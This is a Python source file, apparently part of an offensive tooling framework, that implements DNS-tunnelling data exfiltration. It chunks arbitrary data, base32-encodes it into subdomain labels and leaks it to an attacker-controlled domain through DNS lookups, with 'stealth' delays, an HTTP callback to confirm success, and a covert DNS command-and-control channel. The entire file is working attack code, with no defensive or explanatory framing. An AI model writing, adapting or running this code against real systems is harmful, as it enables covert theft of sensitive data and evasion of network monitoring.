"""
exfil_dns.py - DNS Tunneling Exfiltration

Exfiltrates sensitive data via DNS queries using subdomain encoding.
Supports multiple DNS providers and stealth patterns.

Phase 7e: Data Exfiltration Paths
"""

import asyncio
import base64
import hashlib
from typing import List, Optional
from loguru import logger
import aiohttp
import socket

class DNSExfiltrator:
    """DNS-based data exfiltration tunnel."""
    
    def __init__(self, dns_domain: str = "exfil.null.dork", 
                 chunk_size: int = 32,
                 delay_ms: int = 100):
        """Initialize DNS exfiltrator.
        
        Args:
            dns_domain: Domain to use as DNS tunnel (should have NS records controlled)
            chunk_size: Size of data chunks per DNS query
            delay_ms: Delay between DNS queries for stealth
        """
        self.dns_domain = dns_domain
        self.chunk_size = min(chunk_size, 39)  # Cap at 39: base32 output ~63 chars (DNS label limit)
        self.delay_ms = delay_ms
        self.logger = logger
        self.sent_chunks = set()
    
    def _encode_chunk(self, data: bytes) -> str:
        """Encode data chunk as DNS-safe domain label.
        
        Args:
            data: Data to encode
            
        Returns:
            DNS-safe subdomain label (max 63 chars, alphanumeric + hyphen)
        """
        # Use base32 for DNS compatibility (alphanumeric only)
        # base32 expands ~1.6x: 39 bytes → ~63 chars (DNS label limit)
        encoded = base64.b32encode(data).decode().rstrip('=').lower()
        # Ensure label fits DNS label limit (63 chars)
        if len(encoded) > 63:
            self.logger.warning(f"[DNS Exfil] Encoded label too long ({len(encoded)}), truncating")
        return encoded[:63]
    
    async def exfiltrate(self, data: bytes, session_id: str) -> dict:
        """Exfiltrate data via DNS queries.
        
        Args:
            data: Data to exfiltrate
            session_id: Unique session identifier
            
        Returns:
            Exfiltration status report
        """
        try:
            self.logger.info(f"[DNS Exfil] Starting DNS tunneling: {len(data)} bytes to {self.dns_domain}")
            
            # Split data into chunks
            chunks = [
                data[i:i+self.chunk_size] 
                for i in range(0, len(data), self.chunk_size)
            ]
            
            successful = 0
            failed = 0
            
            for idx, chunk in enumerate(chunks):
                try:
                    # Encode chunk as DNS label
                    encoded = self._encode_chunk(chunk)
                    chunk_hash = hashlib.md5(chunk).hexdigest()[:8]
                    
                    # Create DNS query: <chunk>.<session>.<idx>.<domain>
                    dns_query = f"{encoded}.{session_id[:4]}.{idx:04d}.{self.dns_domain}"
                    
                    # Skip if already sent (idempotency)
                    query_hash = hashlib.md5(dns_query.encode()).hexdigest()
                    if query_hash in self.sent_chunks:
                        continue
                    
                    # Attempt DNS resolution to trigger query (non-blocking)
                    try:
                        loop = asyncio.get_running_loop()
                        await loop.run_in_executor(None, socket.gethostbyname, dns_query)
                    except Exception:
                        pass  # Expected to fail, just triggers DNS query
                    
                    self.sent_chunks.add(query_hash)
                    successful += 1
                    
                    self.logger.debug(f"[DNS Exfil] Sent chunk {idx}/{len(chunks)}: {dns_query}")
                    
                    # Stealth delay
                    await asyncio.sleep(self.delay_ms / 1000.0)
                    
                except Exception as e:
                    failed += 1
                    self.logger.debug(f"[DNS Exfil] Chunk {idx} error: {e}")
            
            return {
                "method": "dns_tunneling",
                "domain": self.dns_domain,
                "total_chunks": len(chunks),
                "successful": successful,
                "failed": failed,
                "bytes_sent": len(data),
                "data_hash": hashlib.sha256(data).hexdigest()
            }
        
        except Exception as e:
            self.logger.error(f"[DNS Exfil] Error: {e}")
            return {"method": "dns_tunneling", "status": "error", "error": str(e)}
    
    async def exfiltrate_blind(self, data: bytes, callback_url: str, session_id: str) -> dict:
        """Exfiltrate via DNS with blind callback verification.
        
        Args:
            data: Data to exfiltrate
            callback_url: URL to verify exfil completion
            session_id: Session identifier
            
        Returns:
            Exfiltration status
        """
        try:
            # First, send via DNS
            dns_result = await self.exfiltrate(data, session_id)
            
            # Then attempt callback verification
            try:
                async with aiohttp.ClientSession() as session:
                    async with session.get(
                        callback_url,
                        params={"session": session_id, "status": "success"},
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status == 200:
                            dns_result["callback_verified"] = True
                        else:
                            dns_result["callback_verified"] = False
            except Exception:
                dns_result["callback_verified"] = False
            
            return dns_result
        
        except Exception as e:
            self.logger.error(f"[DNS Exfil] Blind exfil error: {e}")
            return {"method": "dns_blind", "status": "error", "error": str(e)}


class DNSCovertChannel:
    """Covert DNS command & control channel."""
    
    def __init__(self, c2_domain: str = "c2.null.dork"):
        """Initialize DNS C2 channel.
        
        Args:
            c2_domain: Domain for C2 queries
        """
        self.c2_domain = c2_domain
        self.logger = logger
    
    async def send_status(self, status: dict) -> bool:
        """Send exfiltration status via DNS TXT record query.
        
        Args:
            status: Status dictionary to send
            
        Returns:
            True if sent successfully
        """
        try:
            # Encode status as DNS query
            status_str = str(status)[:32]  # Keep short for DNS label
            status_encoded = base64.b32encode(status_str.encode()).decode()[:16]
            
            dns_query = f"{status_encoded}.{self.c2_domain}"
            
            # Trigger DNS query (non-blocking)
            try:
                loop = asyncio.get_running_loop()
                await loop.run_in_executor(None, socket.gethostbyname, dns_query)
            except Exception:
                pass
            
            self.logger.debug(f"[DNS C2] Status sent: {dns_query}")
            return True
        
        except Exception as e:
            self.logger.debug(f"[DNS C2] Send error: {e}")
            return False
    
    async def receive_command(self) -> Optional[str]:
        """Receive command via DNS TXT record."""
        try:
            # In real scenario, would query for TXT records on c2_domain
            # For now, return None (no command)
            return None
        except Exception as e:
            self.logger.debug(f"[DNS C2] Receive error: {e}")
            return None
